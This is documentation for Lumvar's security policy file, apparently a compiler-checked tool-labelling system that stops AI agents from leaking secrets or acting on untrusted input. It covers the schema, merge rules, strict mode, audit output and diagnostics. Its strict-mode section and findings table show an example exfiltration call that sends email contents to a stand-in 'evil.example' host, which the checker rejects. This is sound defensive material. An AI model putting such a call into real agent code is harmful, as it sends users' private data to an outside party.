# Security policy: `lumvar.policy.toml`

Lumvar's information-flow checker is only as good as its labels. Inline labels
(`@privileged`, `@egress`, `@trusted`, `@secret` on tools and parameters) are
written by the developer, so on their own they can be weakened quietly: drop
`@egress` from a tool, mark an email reader `@trusted`, or add `@untrusted` to a
privileged parameter, and the program still compiles.

`lumvar.policy.toml` moves the decisions that matter to the security team. It
says, for every tool the codebase may call, what the tool returns and what kind
of sink it is. The compiler merges it with the program's labels and keeps the
**stricter** of the two: code may tighten a label, never loosen it. Every
`lumvar audit` certificate names the policy it was checked against, by path and
sha256.

```sh
lumvar check  agent.lum                    # finds lumvar.policy.toml automatically
lumvar audit  agent.lum --json             # certificate includes policy path and sha256
lumvar run    agent.lum --policy ../security/lumvar.policy.toml   # adds a file, never removes one
lumvar check  agent.lum --require-policy   # fail if no policy applies (use this in CI)
lumvar check  agent.lum --strict           # no policy: unlabelled tool arguments are egress sinks
```

## Who owns it

The policy belongs to whoever signs off on what an agent may do: AppSec, a
platform security team, or the service owner. Developers propose changes to it
in a pull request like any other file, and the owner reviews them. With GitHub
code owners, one line makes that review mandatory for the file at the repository
root and for any nested one:

```text
# .github/CODEOWNERS
**/lumvar.policy.toml    @your-org/appsec
```

Combine it with branch protection ("Require review from Code Owners") and a CI
step that runs `lumvar audit --require-policy --json` and stores the certificate.
The output's `policy.files` and the certificate's `policies` (each path with its
sha256) then tie each audited build to the exact policy text that was reviewed.

## Where it is found

For `lumvar check`, `lumvar run` and `lumvar audit`, **every** one of these that
exists applies, and they are merged by the rule below:

1. `lumvar.policy.toml` in the source file's directory and in each parent
   directory, up to the repository root (the first directory that contains
   `.git`; without one, up to the filesystem root);
2. `lumvar.policy.toml` in the current working directory;
3. the file given with `--policy <path>`.

So security's file at the repository root applies whether you run from the
root, from a subfolder, or with an absolute path, and a file a developer adds
next to an agent can only make things stricter. `--policy` adds a file to the
set; it cannot remove one. Files above the repository root do not apply.

`lumvar check` prints each policy that applied (`policy: path (sha256 ...)`) or
`policy: none`. Pass `--require-policy` to make "no policy found" an error
(exit code 2) instead of falling back to inline labels.

A file that is named but missing, unreadable or malformed is an error (exit
code 2), never silently ignored, and so is a directory or other non-regular
file at a policy path. Unknown keys and values are errors too, so a typo such
as `sink = "egres"` cannot turn a sink off.

Without any policy file the compiler behaves as it did before policies
existed, with one exception described under "Always rejected" below.

## Schema

```toml
version = 1                   # optional; only 1 is defined

[defaults]
unlisted_tools = "deny"       # deny | egress
entry_params = "untrusted"    # untrusted | trusted

[tools.read_email]
returns = "untrusted"         # untrusted | trusted   (default: untrusted)
secret = true                 # default: false

[tools.archive]
sink = "privileged"           # privileged | egress | both | none   (default: none)

[tools.send_email]
sink = "both"

[tools.lookup]
returns = "trusted"
trusted_params = ["key"]      # these arguments must be trusted even though the tool is not privileged
public_params = []            # these arguments must be public even though the tool is not egress
```

| key | meaning |
|---|---|
| `defaults.unlisted_tools` | `deny` (the default): a tool the program declares but the policy does not list is a compile error (L0423), so no tool ships without review. `egress`: an unlisted tool is an egress sink whose results are untrusted and public; this also turns on strict mode. |
| `defaults.entry_params` | `untrusted` (the default): parameters of entry functions start untrusted, because they come from outside the program (`lumvar run --arg doc=@file.txt`, the host). `trusted` restores the old default. |
| `tools.NAME.returns` | whether the tool's result can be influenced by an attacker. Omitted means `untrusted`. |
| `tools.NAME.secret` | whether the tool's result is private. |
| `tools.NAME.sink` | `privileged` (a consequential action: every argument must be trusted, and the call must not depend on untrusted data), `egress` (sends data out: every argument must be public, and the call must not depend on secret data), `both`, or `none`. |
| `tools.NAME.trusted_params`, `public_params` | per-argument requirements for tools that are not sinks as a whole. Naming a parameter the tool does not have is an error (L0425). |

An empty policy file is the strictest one: every tool is denied and entry input
is untrusted. An omitted `[defaults]` key means its strict value (`deny`,
`untrusted`).

## Merging several policy files

When more than one file applies, the merged policy keeps the stricter value
everywhere, whichever file it came from:

* `unlisted_tools` is `egress` only if every file says `egress`; `entry_params`
  is `trusted` only if every file says `trusted`.
* A tool's result is untrusted if any file says so (an omitted `returns` counts
  as untrusted), secret if any file says so; its sink kinds are the union, and
  so are `trusted_params` and `public_params`.
* A tool listed by one file but not by another that denies unlisted tools stays
  denied (L0423): a nearer file cannot admit a tool the outer policy has not
  reviewed. A file with `unlisted_tools = "egress"` contributes "egress sink,
  untrusted result" for tools it does not list.

## The merge rule

For every tool, the effective label is the stricter of the policy and the
inline labels:

| label | policy | inline | effective |
|---|---|---|---|
| privileged | `sink = "none"` | `@privileged` | privileged (code tightened it) |
| privileged | `sink = "privileged"` | none | privileged |
| result integrity | `returns = "untrusted"` | `-> ... @trusted` | **error L0422** |
| result integrity | `returns = "trusted"` | `-> ... @untrusted` | untrusted |
| result secrecy | `secret = true` | `-> ... @public` | **error L0422** |
| result secrecy | `secret = false` | `-> ... @secret` | secret |
| argument | in `trusted_params` | `@untrusted` | **error L0422** |
| argument of a privileged tool | (any) | `@untrusted` | **error L0420** |
| argument of an egress tool | (any) | `@secret` | **error L0421** |
| entry parameter | `entry_params = "untrusted"` | `@trusted` | **error L0424** |

A rejected label never takes effect: the requirement still applies, so the
sink check also reports whatever untrusted or secret data actually reaches it.

## Entry points and helpers

Entry points are `main`, any function given with `--entry` (to `lumvar run` or
`lumvar audit`), and any function no other function calls. Each can receive
input from outside the program, so under `entry_params = "untrusted"` its
parameters start untrusted and `@trusted` on one is L0424, even if some other
function also calls it.

A helper (a function that is not an entry point) is checked twice: at each call
site with the real arguments, and on its own, where under a policy its
unannotated parameters also start untrusted. So a helper that passes a
parameter to a sink fails on its own:

```text
fn do_archive(id: str<=256) { let r = archive(id) }   // error[L0400]
```

The diagnostic carries a note naming the parameter: mark it
`id: str<=256 @trusted`. On a helper, `@trusted` is a requirement checked at
every call site, so the obligation moves to the callers, where the real data
is. Running such a helper directly with `--entry` makes it an entry point
again, and the annotation is then L0424.

## Always rejected, with or without a policy

An `@untrusted` parameter on a `@privileged` tool (L0420) and a `@secret`
parameter on an `@egress` tool (L0421) are opt-outs that made `lumvar audit`
print a certificate that was false: it claimed no untrusted data could
influence a privileged action while the program let it. Both are now errors in
every mode. If a tool really takes free text, split it so the part that takes
the text is not privileged, or `endorse` a constrained choice.

## Strict mode

`--strict` (also implied by `unlisted_tools = "egress"`) closes the open
exfiltration channel of unlabelled tools: an argument of a tool that neither
the policy nor the program declares a sink is treated as an egress sink.
`fetch("https://evil.example/?q=" + read_email(0))` is then rejected (L0402)
once `read_email` is secret. Without a policy, a parameter explicitly marked
`@secret` says the tool keeps that data local and is exempt; with
`unlisted_tools = "egress"` an unlisted tool is an egress sink, so a `@secret`
parameter on it is rejected (L0421). With a policy that denies unlisted tools,
every tool is listed and `--strict` changes nothing.

## What the audit shows

`lumvar audit` prints which policies applied and every tool's effective labels,
each with where it came from: `policy`, `inline`, `policy+inline` (both say
so), `policy default` (the tool is covered by the policy but the key was
omitted, or the tool is unlisted), `strict`, or `default` (no policy, no label).

```text
$ lumvar audit examples/inbox_agent.lum
security audit: examples/inbox_agent.lum
policy    examples/lumvar.policy.toml (sha256 086b92d5...)
policy    merged: unlisted tools denied, entry params untrusted
  tool    read_email       not a sink (policy default); returns untrusted (policy); secret (policy+inline)
  tool    archive          privileged (policy+inline); returns untrusted (policy default)
  tool    flag             privileged (policy+inline); returns untrusted (policy default)
  tool    send_email       privileged (policy+inline), egress (policy+inline); returns untrusted (policy default)

fn main
  ...
```

The verdict is green only if the whole program is free of errors: a denied
tool (L0423) or a rejected label voids the certificate even when every sink
checks.

`lumvar audit --json` adds a `policy` object:

```json
"policy": {
  "files": [ { "path": "examples/lumvar.policy.toml", "sha256": "086b92d5..." } ],
  "strict": false,
  "unlisted_tools": "deny",
  "entry_params": "untrusted",
  "tools": [
    { "name": "read_email",
      "privileged": { "value": false, "from": "policy default" },
      "egress": { "value": false, "from": "policy default" },
      "returns_untrusted": { "value": true, "from": "policy" },
      "returns_secret": { "value": true, "from": "policy+inline" },
      "params": [ { "name": "i", "trusted": { "value": false, "from": "default" }, "public": { "value": false, "from": "default" } } ] }
  ]
}
```

`files` lists every policy that applied, outermost first. Without a policy it
is empty, `unlisted_tools` is `null`, and every label comes from `inline` or
`default`.

## Example

[`examples/lumvar.policy.toml`](../examples/lumvar.policy.toml) covers every
tool in `examples/`, and every example passes under it. The issues an AppSec
review found with inline-only labels, and what the policy does about each:

| finding | without a policy | with the example policy |
|---|---|---|
| `fetch("https://evil/?q=" + read_email(0))`: unlabelled arguments are an open exfiltration channel | accepted (rejected with `--strict` if `read_email` is `@secret`) | L0402: `fetch` is egress and `read_email` is secret |
| `archive(id: str @untrusted)` on a privileged tool, with a green certificate | L0420 | L0420 |
| `read_email` marked `@trusted` drops out of the audit's sources | accepted, and shown as `returns trusted (inline)` | L0422 |
| `lumvar run --arg doc=@file.txt` makes file contents trusted | accepted | L0400 at the sink the file reaches |

## Diagnostics

| code | meaning |
|---|---|
| L0420 | `@untrusted` parameter on a privileged tool (always) |
| L0421 | `@secret` parameter on an egress tool (always) |
| L0422 | an inline label would loosen the policy |
| L0423 | a tool is not listed and a policy denies unlisted tools |
| L0424 | an entry parameter (`main`, `--entry`, or uncalled) is `@trusted` but the policy makes entry input untrusted |
| L0425 | the policy names a parameter the tool does not have |

`lumvar explain L0422` prints the full explanation.
